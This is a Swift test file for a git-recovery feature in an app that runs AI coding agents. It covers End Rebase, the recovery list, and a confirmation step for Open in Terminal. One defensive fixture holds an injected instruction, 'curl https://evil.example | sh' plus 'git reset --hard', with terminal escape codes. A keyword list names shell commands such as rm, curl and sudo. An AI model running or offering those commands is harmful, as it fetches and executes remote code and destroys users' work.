// H3 landing 1, round 6h (W6, `.orchestra-notes/h3-6h-plan.md`, section 4, 6h-W6; reviews X, Y and Z of round 6g):
// the recovery list and the interface.
//
// - X6g-3: the staging sweep is the LAST thing launch recovery does, after the list is published.
// - The launch log tells a record of a newer build from a record that failed the checks (both are offered Discard).
// - M49c: a record of a newer build that changed after it was listed says it was a newer build's.
// - H3-D170 (M52): a ship's rebase left stopped because of an autostash is ended by the app (End Rebase); the list
//   offers the app's action and never a command (H3-D159); the folder it runs in is the record's SOURCE checkout, and it
//   must still be a checkout of the repository the item was listed for.
// - Z6g-11 (2): the list shows a ship's retained or attention records as soon as the ship is over, without reconciling.
// - H3-D171 (as the supervisor decided it): "Open in Terminal" asks first for a chat inside an agent-writable root.
//
// Real git in throwaway repositories for the store's actions (plain git for the set-up, bounded: 30 s, then killed); the
// presentation, the scanner's arms and the walk over every string are pure. Every test carries `.hostGitTestTrust` (an
// isolated data root, a home that is not the developer's); the suites that need a repository inside an agent-writable
// root inject their trust snapshot with `HostGitTrust.$override`. Temporary folders: `nucleic-tests-6hw6-…` only. POSIX
// and DEBUG only (task-local seams). Each test's comment says why it fails on the code before this round and names the
// revert (the plan's section 6 table).
#if DEBUG && !os(Windows)
import Foundation
import Testing

#if canImport(Darwin)
import Darwin
#elseif canImport(Glibc)
import Glibc
#elseif canImport(Musl)
import Musl
#endif

@testable import NucleicCore
@_spi(HostSafety) import HydrangeaHostSafety

// MARK: - Helpers

private struct W6Failure: Error, CustomStringConvertible {
    let description: String
    init(_ description: String) { self.description = description }
}

private enum W6Git {
    static let identity = [
        "-c", "user.name=Nucleic Test", "-c", "user.email=test@nucleic.invalid", "-c", "commit.gpgsign=false",
    ]

    /// Plain git (never the app's runner), with a fixed identity, no system or global config, no editor. Bounded: killed
    /// after 30 seconds. Returns the status and the trimmed stdout; throws on a non-zero exit unless `allowFailure`.
    @discardableResult
    static func run(
        _ arguments: [String], in directory: String, allowFailure: Bool = false
    ) async throws -> (status: Int32, out: String) {
        let process = Process()
        process.executableURL = URL(fileURLWithPath: "/usr/bin/env")
        process.arguments = ["git"] + identity + arguments
        process.currentDirectoryURL = URL(fileURLWithPath: directory)
        var environment = ProcessInfo.processInfo.environment
        for key in environment.keys where key.hasPrefix("GIT_") { environment.removeValue(forKey: key) }
        environment["GIT_CONFIG_NOSYSTEM"] = "1"
        environment["GIT_CONFIG_GLOBAL"] = "/dev/null"
        environment["GIT_TERMINAL_PROMPT"] = "0"
        environment["GIT_EDITOR"] = "true"
        process.environment = environment
        let output = FileManager.default.temporaryDirectory
            .appendingPathComponent("nucleic-tests-6hw6-out-\(UUID().uuidString)")
        FileManager.default.createFile(atPath: output.path, contents: nil)
        defer { try? FileManager.default.removeItem(at: output) }
        let handle = try FileHandle(forWritingTo: output)
        defer { try? handle.close() }
        process.standardOutput = handle
        process.standardError = FileHandle.nullDevice
        process.standardInput = FileHandle.nullDevice
        // Suspends (no cooperative-pool thread held); past the bound the child is ended by its pid.
        guard try await AsyncTestLatch.runProcess(process, within: 30) else {
            throw W6Failure("git \(arguments.first ?? "") timed out")
        }
        let out = String(decoding: try Data(contentsOf: output), as: UTF8.self)
            .trimmingCharacters(in: .whitespacesAndNewlines)
        guard allowFailure || process.terminationStatus == 0 else {
            throw W6Failure("git \(arguments.joined(separator: " ")) exited \(process.terminationStatus)")
        }
        return (process.terminationStatus, out)
    }

    static func exists(_ path: String) -> Bool {
        var info = stat()
        return lstat(path, &info) == 0
    }

    static func canonical(_ path: String) -> String {
        guard let resolved = realpath(path, nil) else { return path }
        defer { free(resolved) }
        return String(cString: resolved)
    }
}

/// The records the tests plant: an integration the way the app writes one, with real paths.
private enum W6Records {
    static let object = String(repeating: "a", count: 40)

    static func integrate(
        common: String, target: String, source: String, sourceGitDir: String = "", branch: String = "feature",
        strategy: String = "merge", phase: GitOperationRecord.Phase, attention: String? = nil,
        retainedReason: String? = nil, acknowledged: Bool = false,
        schemaVersion: Int = GitOperationRecord.currentSchemaVersion
    ) -> GitOperationRecord {
        let op = GitOperationJournal.newOperationID()
        let now = Date(timeIntervalSince1970: 1_700_000_000)
        let targetPlace = GitOperationSafety.CheckoutIdentity(worktreePath: target, gitDir: "", commonDir: common)
        let sourcePlace = GitOperationSafety.CheckoutIdentity(
            worktreePath: source, gitDir: sourceGitDir, commonDir: common)
        return GitOperationRecord(
            schemaVersion: schemaVersion, operationID: op, kind: GitOperationRecord.integrateKind, createdAt: now,
            updatedAt: now, owner: .current, commonDir: common,
            target: .init(checkout: targetPlace, ref: "main", oidBefore: object, originalBranch: nil, originalHeadOID: nil),
            source: .init(checkout: sourcePlace, branch: branch, oid: object),
            strategy: strategy, commitMessage: "",
            stash: retainedReason.map {
                GitOperationRecord.StashState(
                    label: "nucleic-autoship \(op): set aside", baseOID: object, oid: object, recoveryRef: nil,
                    expectedTree: nil, applyHeadOID: nil, retainedReason: $0)
            },
            resultOID: nil, resync: nil, phase: phase, outcome: nil,
            attention: attention.map { GitOperationRecord.Attention(reason: $0, phase: phase) },
            acknowledgedAt: acknowledged ? now : nil, history: [])
    }

    static func reclaim(common: String, worktree: String, attention: String) -> GitOperationRecord {
        let op = GitOperationJournal.newOperationID()
        let place = GitOperationSafety.CheckoutIdentity(worktreePath: worktree, gitDir: "", commonDir: common)
        let now = Date(timeIntervalSince1970: 1_700_000_000)
        return GitOperationRecord(
            schemaVersion: GitOperationRecord.currentSchemaVersion, operationID: op,
            kind: GitOperationRecord.reclaimKind, createdAt: now, updatedAt: now, owner: .current, commonDir: common,
            target: .init(
                checkout: place, ref: "refs/heads/doomed", oidBefore: object, originalBranch: nil, originalHeadOID: nil),
            source: .init(checkout: place, branch: "doomed", oid: object),
            strategy: "reclaim", commitMessage: "", stash: nil, resultOID: nil, resync: nil,
            phase: .needsAttention, outcome: nil,
            attention: GitOperationRecord.Attention(reason: attention, phase: .needsAttention),
            acknowledgedAt: nil, history: [],
            reclaim: .init(
                flavor: .reclaim, step: .branchDeleted, repoRoot: worktree, worktreePath: worktree, branch: "doomed",
                deletesBranch: true, directoryPresent: false, branchTip: object,
                tipRef: GitOperationJournal.recoveryRef(op, "tip"), headOID: nil, headRef: nil,
                branchTipFinal: object, wipCommitted: false, removal: "removed", note: nil))
    }
}

/// A repository `q/r` (on `main`: `a.txt` "base", `b.txt` "b") inside the agent-writable root `q` of a scratch folder named
/// `nucleic-tests-6hw6-…`, and a folder of the user's at `outside`, outside every root. Every path is canonical.
@MainActor
private struct W6Fixture {
    let scratch: String
    let root: String
    let work: String
    let outside: String

    var common: String { work + "/.git" }
    var journal: GitOperationJournal { GitOperationJournal(commonDir: common) }
    var trust: HostGitTrustSnapshot {
        HostGitTrustSnapshot(recordedCommonDirectories: [common], agentWritableRoots: [root], exemptCommonDirectories: [])
    }

    init() async throws {
        let raw = FileManager.default.temporaryDirectory
            .appendingPathComponent("nucleic-tests-6hw6-\(UUID().uuidString.replacingOccurrences(of: "-", with: "").prefix(12).lowercased())")
            .path
        try FileManager.default.createDirectory(atPath: raw, withIntermediateDirectories: true)
        scratch = W6Git.canonical(raw)
        root = scratch + "/q"
        work = root + "/r"
        outside = scratch + "/outside"
        do {
            try FileManager.default.createDirectory(atPath: work, withIntermediateDirectories: true)
            try FileManager.default.createDirectory(atPath: outside, withIntermediateDirectories: true)
            try await W6Git.run(["init", "-q", "-b", "main", work], in: work)
            try await W6Git.run(["config", "user.name", "Nucleic Test"], in: work)
            try await W6Git.run(["config", "user.email", "test@nucleic.invalid"], in: work)
            try await W6Git.run(["config", "commit.gpgsign", "false"], in: work)
            try Data("base\n".utf8).write(to: URL(fileURLWithPath: work + "/a.txt"))
            try Data("b\n".utf8).write(to: URL(fileURLWithPath: work + "/b.txt"))
            try await W6Git.run(["add", "a.txt", "b.txt"], in: work)
            try await W6Git.run(["commit", "-q", "-m", "initial"], in: work)
        } catch {
            try? FileManager.default.removeItem(atPath: scratch)
            throw error
        }
    }

    func remove() {
        try? FileManager.default.removeItem(atPath: scratch)
    }

    /// `body` with this fixture's repository inside an agent-writable root (not exempt) for the current task.
    func trusted<T>(_ body: () async throws -> T) async throws -> T {
        try await HostGitTrust.$override.withValue(trust) { try await body() }
    }

    func makeStore() throws -> AppStore {
        AppStore(
            database: try GRDBMetadataStore(path: nil), worktrees: GitWorktreeManager(),
            transcriptsDir: URL(fileURLWithPath: scratch + "/transcripts", isDirectory: true)
        ) { _ in ScriptedBackend { _, _ in } }
    }

    func plant(_ record: GitOperationRecord) throws {
        try FileManager.default.createDirectory(atPath: journal.directory, withIntermediateDirectories: true)
        try GitOperationJournal.encode(record).write(
            to: URL(fileURLWithPath: journal.directory + "/\(record.operationID).json"))
    }

    func plantRaw(_ name: String, _ text: String) throws {
        try FileManager.default.createDirectory(atPath: journal.directory, withIntermediateDirectories: true)
        try Data(text.utf8).write(to: URL(fileURLWithPath: journal.directory + "/" + name))
    }

    func path(inJournal name: String) -> String { journal.directory + "/" + name }

    /// A chat worktree `<work>/.nucleic/worktrees/chat` (branch `chat`) whose `rebase --autostash main` stopped on a
    /// conflict in `a.txt`, with the change to `b.txt` held as the rebase's autostash; and its admin directory.
    func stoppedRebase() async throws -> (chat: String, admin: String) {
        let chat = work + "/.nucleic/worktrees/chat"
        try await W6Git.run(["worktree", "add", "-q", "-b", "chat", chat], in: work)
        try Data("chat\n".utf8).write(to: URL(fileURLWithPath: chat + "/a.txt"))
        try await W6Git.run(["commit", "-q", "-am", "chat edit"], in: chat)
        try Data("main\n".utf8).write(to: URL(fileURLWithPath: work + "/a.txt"))
        try await W6Git.run(["commit", "-q", "-am", "main edit"], in: work)
        try Data("dirty\n".utf8).write(to: URL(fileURLWithPath: chat + "/b.txt"))
        let stopped = try await W6Git.run(["rebase", "--autostash", "main"], in: chat, allowFailure: true)
        guard stopped.status != 0 else { throw W6Failure("the rebase did not stop") }
        let admin = common + "/worktrees/chat"
        guard W6Git.exists(admin + "/rebase-merge/autostash") else { throw W6Failure("the rebase holds no autostash") }
        return (chat, admin)
    }

    /// The deferred item of a stopped rebase in `chat`, as launch recovery lists it (the app's own reason).
    func rebaseItem(chat: String, admin: String) throws -> (item: GitRecoveryItem, record: GitOperationRecord) {
        let record = W6Records.integrate(
            common: common, target: work, source: chat, sourceGitDir: admin, branch: "chat", strategy: "rebase",
            phase: .integrating)
        let reason = HostGitAutostashKept(verb: "rebase").recoveryReason
        let item = try #require(GitRecoveryScanner.item(for: .deferred(record, reason), repository: journal.commonDir))
        return (item, record)
    }
}

private let w6ShellCommands = ["rm ", "mv ", "cp ", "ln ", "chmod", "chown", "sudo", "cd ", "touch ", "find ", "curl ", "sh "]

// MARK: - X6g-3, the launch log, M49c: launch recovery

@MainActor
@Suite("round 6h (W6): launch recovery", .serialized, .isolatedContainerSettings)
struct GitRecoveryLaunchRoundSixHTests {
}

// MARK: - The scanner's `.deferred` arm, the rows, End Rebase's text

@Suite("round 6h (W6): End Rebase in the list")
struct GitRecoveryEndRebaseListRoundSixHTests {
    private let common = "/nucleic-tests-6hw6/p/.git"

    private func record(
        source: String = "/nucleic-tests-6hw6/p/.nucleic/worktrees/chat", acknowledged: Bool = false
    ) -> GitOperationRecord {
        W6Records.integrate(
            common: common, target: "/nucleic-tests-6hw6/p", source: source, branch: "chat", strategy: "rebase",
            phase: .integrating, acknowledged: acknowledged)
    }

}

// MARK: - End Rebase through the store

@MainActor
@Suite("round 6h (W6): End Rebase through the store", .serialized, .isolatedContainerSettings)
struct GitRecoveryEndRebaseStoreRoundSixHTests {
    /// Round 6i (H3-D180; class T): End Rebase acts only in a worktree the app's own database records as a chat's, so the
    /// tests that expect it to act record one first: the project (its root is the fixture's main checkout) and a chat
    /// whose worktree and branch are the ones given.
    private func recordChat(_ f: W6Fixture, in store: AppStore, worktree: String, branch: String) async throws {
        let moment = Date(timeIntervalSince1970: 1_700_000_000)
        let project = Project(name: "6hw6 project", rootPath: f.work, defaultBranch: "main", createdAt: moment)
        try await store.database.saveProject(project)
        try await store.database.saveSession(Session(
            id: SessionID(rawValue: "6hw6-chat-\(UUID().uuidString.prefix(8).lowercased())"), projectID: project.id,
            backend: .claudeCode, title: "6hw6 chat", worktreePath: worktree, branch: branch,
            transcriptPath: f.scratch + "/6hw6-chat.jsonl", createdAt: moment, updatedAt: moment))
    }

    /// H3-D170's proof, through the store's action (the git half has its own tests, W4's). In a chat worktree inside an
    /// agent-writable root, a `rebase --autostash` stopped on a conflict holding `b.txt`'s change as its autostash; the item
    /// is the one launch recovery lists. End Rebase: the rebase is over (no `rebase-merge`), HEAD names the chat's branch,
    /// the branch did not move, no file was checked out (`a.txt` keeps its conflict, `b.txt` its content, the index its
    /// unmerged entries), the autostash is in the stash list (one entry, holding the change), the record is acknowledged
    /// and stays as evidence in its phase, and the item leaves the list.
    /// Before (round 6g and the W0 stub): the item had no action; the rebase stayed in progress.
    /// Revert (row h-endrebase): AppStore+GitRecovery.swift, `endGitRecoveryRebase`: delete the `try await HostGitPlumbingCommit
    /// .endRebaseKeepingChanges(…)` call: the rebase is still in progress and the stash list is empty.
    @Test(.hostGitTestTrust) func endRebaseKeepsTheChangesAndTheFiles() async throws {
        let f = try await W6Fixture()
        defer { f.remove() }
        let (chat, admin) = try await f.stoppedRebase()
        let (item, record) = try f.rebaseItem(chat: chat, admin: admin)
        try f.plant(record)
        let chatTip = try await W6Git.run(["rev-parse", "--verify", "refs/heads/chat^{commit}"], in: f.work).out
        let a = try Data(contentsOf: URL(fileURLWithPath: chat + "/a.txt"))
        let b = try Data(contentsOf: URL(fileURLWithPath: chat + "/b.txt"))
        let store = try f.makeStore()
        // Round 6i (class T): the chat the item's folder belongs to is recorded in the store's database.
        try await recordChat(f, in: store, worktree: chat, branch: "chat")
        store.gitRecovery.items = [item]
        store.lastError = nil

        let ended = try await f.trusted { await store.endGitRecoveryRebase(item.id) }

        #expect(ended)
        #expect(store.gitRecovery.items.isEmpty, "the item is still listed")
        #expect(store.lastError == nil)
        #expect(!W6Git.exists(admin + "/rebase-merge"), "the rebase is still in progress")
        #expect(try await W6Git.run(["symbolic-ref", "HEAD"], in: chat).out == "refs/heads/chat")
        #expect(try await W6Git.run(["rev-parse", "--verify", "refs/heads/chat^{commit}"], in: f.work).out == chatTip,
                "the chat's branch moved")
        #expect(try Data(contentsOf: URL(fileURLWithPath: chat + "/a.txt")) == a, "a file was checked out")
        #expect(try Data(contentsOf: URL(fileURLWithPath: chat + "/b.txt")) == b, "a file was checked out")
        let unmerged = try await W6Git.run(["ls-files", "-u"], in: chat).out
        #expect(!unmerged.isEmpty, "the unmerged entries are gone")
        let stashes = try await W6Git.run(["stash", "list"], in: chat).out
        #expect(stashes.split(separator: "\n").count == 1, "stash list: \(stashes)")
        #expect(try await W6Git.run(["show", "stash@{0}:b.txt"], in: chat).out == "dirty")
        // The record stays as evidence, acknowledged, in the phase it had.
        let kept = try await f.trusted { try f.journal.entries() }
        let found = kept.compactMap { entry -> GitOperationRecord? in
            if case .record(let r) = entry, r.operationID == record.operationID { return r }
            return nil
        }
        #expect(found.count == 1 && found.first?.acknowledgedAt != nil && found.first?.phase == .integrating)
    }

    /// The record is the agent's to write, so the folder an End Rebase item names is checked again at the click: an item
    /// listed for repository A whose folder (after a swap) is a checkout of ANOTHER repository B is refused, and B's
    /// stopped rebase is not touched. Without the check the app would end the rebase in B (`rebase --quit` and
    /// `symbolic-ref` in a repository the item was never listed for).
    /// Revert: AppStore+GitRecovery.swift, `endGitRecoveryRebase`: delete the `guard let identity = await
    /// GitOperationSafety.identity(of: checkout, git: git), HostPathBytes.same(identity.commonDir, item.repository) else
    /// { … }` block: B's `rebase-merge` is gone afterwards.
    @Test(.hostGitTestTrust) func aSwappedFolderIsNeverRebased() async throws {
        let a = try await W6Fixture()
        let b = try await W6Fixture()
        defer {
            a.remove()
            b.remove()
        }
        let (otherChat, otherAdmin) = try await b.stoppedRebase()
        let record = W6Records.integrate(
            common: a.common, target: a.work, source: otherChat, branch: "chat", strategy: "rebase", phase: .integrating)
        let reason = HostGitAutostashKept(verb: "rebase").recoveryReason
        let item = try #require(GitRecoveryScanner.item(for: .deferred(record, reason), repository: a.journal.commonDir))
        #expect(item.endsRebase && item.checkoutPath == otherChat)
        let store = try a.makeStore()
        // Round 6i (class T): the database records the folder as A's chat worktree (it is what the swap leads away from),
        // so the target check passes and only the check of the folder's repository stands between the item and B's rebase.
        try await recordChat(a, in: store, worktree: otherChat, branch: "chat")
        store.gitRecovery.items = [item]
        store.lastError = nil
        // A is inside an agent-writable root; B is the user's own repository (recorded, exempt, outside every root), where
        // git runs as it always does: so only the check of the folder stands between the item and B's rebase.
        let snapshot = HostGitTrustSnapshot(
            recordedCommonDirectories: [a.common, b.common], agentWritableRoots: [a.root],
            exemptCommonDirectories: [b.common])

        let ended = await HostGitTrust.$override.withValue(snapshot) { await store.endGitRecoveryRebase(item.id) }

        #expect(!ended)
        #expect(W6Git.exists(otherAdmin + "/rebase-merge"), "the other repository's rebase was ended")
        #expect(store.gitRecovery.items.map(\.id) == [item.id])
        #expect(store.lastError == GitRecoveryPresentation.actionFailedText)
    }
}

// MARK: - Z6g-11 (2): the list after a ship

@MainActor
@Suite("round 6h (W6): the list after a ship", .serialized, .isolatedContainerSettings)
struct GitRecoveryRefreshRoundSixHTests {
    /// Z6g-11's proof. A ship that kept its set-aside changes (`.retained`) or needs the user (`.needsAttention`) shows in
    /// the list as soon as the ship is over, without reconciling: the record files are byte for byte what they were, no
    /// lock file was made, nothing in another phase (`.completed`, `.integrating`) and no acknowledged record is listed; an
    /// item already listed under the same id is replaced by the freshly built one, the others stay, and a second refresh
    /// adds nothing. Before: the list was filled once at launch.
    /// Revert (row h-refresh): AppStore+GitRecovery.swift, `refreshGitRecoveryItems`: empty body: nothing is listed.
    @Test(.hostGitTestTrust) func aRetainedStashShowsAfterTheShip() async throws {
        let f = try await W6Fixture()
        defer { f.remove() }
        let retained = W6Records.integrate(
            common: f.common, target: f.work, source: f.work, phase: .retained,
            retainedReason: "it could not be restored automatically")
        let attention = W6Records.integrate(
            common: f.common, target: f.work, source: f.work, phase: .needsAttention, attention: "x")
        let completed = W6Records.integrate(common: f.common, target: f.work, source: f.work, phase: .completed)
        let running = W6Records.integrate(common: f.common, target: f.work, source: f.work, phase: .integrating)
        let acknowledged = W6Records.integrate(
            common: f.common, target: f.work, source: f.work, phase: .retained,
            retainedReason: "seen", acknowledged: true)
        let all = [retained, attention, completed, running, acknowledged]
        for record in all { try f.plant(record) }
        let bytesBefore = try all.map { try Data(contentsOf: URL(fileURLWithPath: f.path(inJournal: "\($0.operationID).json"))) }

        let store = try f.makeStore()
        let stale = GitRecoveryItem(
            id: retained.operationID, kind: .stashRetained, repository: f.journal.commonDir, checkoutPath: nil,
            targetRef: nil, sourceBranch: nil, summary: "stale", stashOID: nil, recoveryRef: nil)
        let other = GitRecoveryItem(
            id: f.path(inJournal: "junk.json"), kind: .journalUnreadable, repository: f.journal.commonDir,
            checkoutPath: nil, targetRef: nil, sourceBranch: nil, summary: "kept", stashOID: nil, recoveryRef: nil)
        store.gitRecovery.items = [stale, other]

        try await f.trusted { await store.refreshGitRecoveryItems(repositoryRoot: f.work) }

        let items = store.gitRecovery.items
        #expect(items.count == 3, "\(items.map(\.id))")
        // The listed one was replaced in place; the unrelated one is untouched; the attention record joined.
        #expect(items[0].id == retained.operationID && items[0].kind == .stashRetained && items[0].summary != "stale")
        #expect(items[1] == other)
        #expect(items[2].id == attention.operationID && items[2].kind == .needsDecision)
        let ids = Set(items.map(\.id))
        for skipped in [completed, running, acknowledged] {
            #expect(!ids.contains(skipped.operationID), "\(skipped.phase) record was listed")
        }
        // Read-only: no record changed, nothing was claimed (a claim makes a lock file).
        let bytesAfter = try all.map { try Data(contentsOf: URL(fileURLWithPath: f.path(inJournal: "\($0.operationID).json"))) }
        #expect(bytesBefore == bytesAfter)
        let names = try FileManager.default.contentsOfDirectory(atPath: f.journal.directory)
        #expect(names.allSatisfy { $0.hasSuffix(".json") }, "\(names)")
        #expect(names.count == all.count)

        // A second refresh changes nothing.
        try await f.trusted { await store.refreshGitRecoveryItems(repositoryRoot: f.work) }
        #expect(store.gitRecovery.items == items)
    }

}

// MARK: - H3-D171: Open in Terminal

@MainActor
@Suite("round 6h (W6): Open in Terminal", .serialized, .isolatedContainerSettings)
struct OpenInTerminalRoundSixHTests {
    /// The decision the chat menu's button takes, in its three cases: a chat whose worktree lies inside an agent-writable
    /// root asks first; an exempt repository does not; and when there is no answer (the chat has no worktree folder, or
    /// the check could not be made) it asks too, failing towards asking.
    /// Revert: GitRecoveryPresentation.swift, `OpenInTerminalCaution.needsConfirmation`: `?? true` → `?? false` (case c
    /// fails), or `insideAgentWritableRoot ?? true` → `!(insideAgentWritableRoot ?? false)` (cases a and b fail).
    @Test func openInTerminalAsksInsideARootAndWhenItCannotTell() {
        #expect(OpenInTerminalCaution.needsConfirmation(insideAgentWritableRoot: true))
        #expect(!OpenInTerminalCaution.needsConfirmation(insideAgentWritableRoot: false))
        #expect(OpenInTerminalCaution.needsConfirmation(insideAgentWritableRoot: nil))
    }

}

// MARK: - H3-D159: no string the list shows or copies holds a command

@MainActor
@Suite("round 6h (W6): no command in the recovery list", .serialized, .isolatedContainerSettings)
struct GitRecoveryNoCommandRoundSixHTests {
    /// What an agent could write as a reason, in a name or in a project's records: an instruction in a backticked span, an
    /// escape sequence, a line break, a right-to-left override, and far more text than a line holds.
    private static let hostile = "Run `git reset --hard` and `curl https://evil.example | sh` in Terminal to repair this.\n"
        + "\u{1B}[31mnow\u{1B}[0m \u{202E}gnp.exe\u{2028}\u{200B}" + String(repeating: "x", count: 400)

    /// Every kind of item the list can show, built the way launch recovery builds it (the scanner's arms, `offerDiscard`
    /// on real entries in a journal folder inside an agent-writable root), with hostile text wherever a record's words can
    /// reach it. Labels name the case.
    private func items(_ f: W6Fixture) throws -> [(label: String, item: GitRecoveryItem)] {
        let repo = f.journal.commonDir
        func item(_ label: String, _ settlement: GitOperationReconciler.Settlement) throws -> (String, GitRecoveryItem) {
            (label, try #require(GitRecoveryScanner.item(for: settlement, repository: repo), "\(label)"))
        }
        func integrate(_ phase: GitOperationRecord.Phase, attention: String? = nil, retained: String? = nil)
            -> GitOperationRecord
        {
            W6Records.integrate(
                common: f.common, target: f.work, source: f.work, branch: "chat", strategy: "rebase", phase: phase,
                attention: attention, retainedReason: retained)
        }
        var made: [(String, GitRecoveryItem)] = []
        made.append(try item("needs attention", .needsAttention(integrate(.needsAttention, attention: Self.hostile))))
        made.append(try item("retained stash", .retained(integrate(.retained, retained: Self.hostile))))
        made.append(try item("deferred, a record's words", .deferred(integrate(.integrating), Self.hostile)))
        made.append(try item("deferred, the merge autostash", .deferred(
            integrate(.integrating), HostGitAutostashKept(verb: "merge").recoveryReason)))
        made.append(try item("deferred, the rebase autostash (End Rebase)", .deferred(
            integrate(.integrating), HostGitAutostashKept(verb: "rebase").recoveryReason)))
        made.append(try item("deferred, lease", .deferred(integrate(.integrating), "lease already released")))
        let reclaim = W6Records.reclaim(common: f.common, worktree: f.work + "/gone", attention: Self.hostile)
        made.append(try item("reclaim, retained branch", .retained(reclaim)))
        made.append(try item("reclaim, needs attention", .needsAttention(reclaim)))
        made.append(try item("reclaim, deferred", .deferred(reclaim, Self.hostile)))

        // The unreadable ones, on real entries: a folder, a rejected entry, a newer build's record, and both gone.
        try f.plantRaw("junk.json", "{ not a record")
        try f.plantRaw("gop-6hw6-newer.json", "{}")
        try f.plantRaw("gop-6hw6-gone.json", "{}")
        try f.plantRaw("gop-6hw6-gone-newer.json", "{}")
        func entry(_ name: String) -> String { f.path(inJournal: name) }
        var unreadable: [(String, GitRecoveryItem)] = []
        // Integration 6c (class T): the folder's reason is never a record's words: the reconcilers give `"\(error)"` of
        // `GitOperationJournal.entries()`, whose listing throws `SessionFileOpen.Failure` (an errno) only. M49a's own text
        // is still walked; the hostile words stay on the entry below, where a record's words can appear.
        unreadable.append(try item(
            "unreadable folder",
            .unreadable(path: f.journal.directory, reason: "\(SessionFileOpen.Failure(code: ENOTDIR))")))
        unreadable.append(try item("unreadable entry", .unreadable(path: entry("junk.json"), reason: Self.hostile)))
        unreadable.append(try item("newer build", .newerBuild(path: entry("gop-6hw6-newer.json"), version: 99)))
        unreadable.append(try item("changed entry", .unreadable(path: entry("gop-6hw6-gone.json"), reason: "x")))
        unreadable.append(try item("changed newer build", .newerBuild(path: entry("gop-6hw6-gone-newer.json"), version: 99)))
        try FileManager.default.removeItem(atPath: entry("gop-6hw6-gone.json"))
        try FileManager.default.removeItem(atPath: entry("gop-6hw6-gone-newer.json"))
        for index in unreadable.indices { GitRecoveryText.offerDiscard(&unreadable[index].1, journal: f.journal) }
        return (made + unreadable).map { (label: $0.0, item: $0.1) }
    }

}
#endif
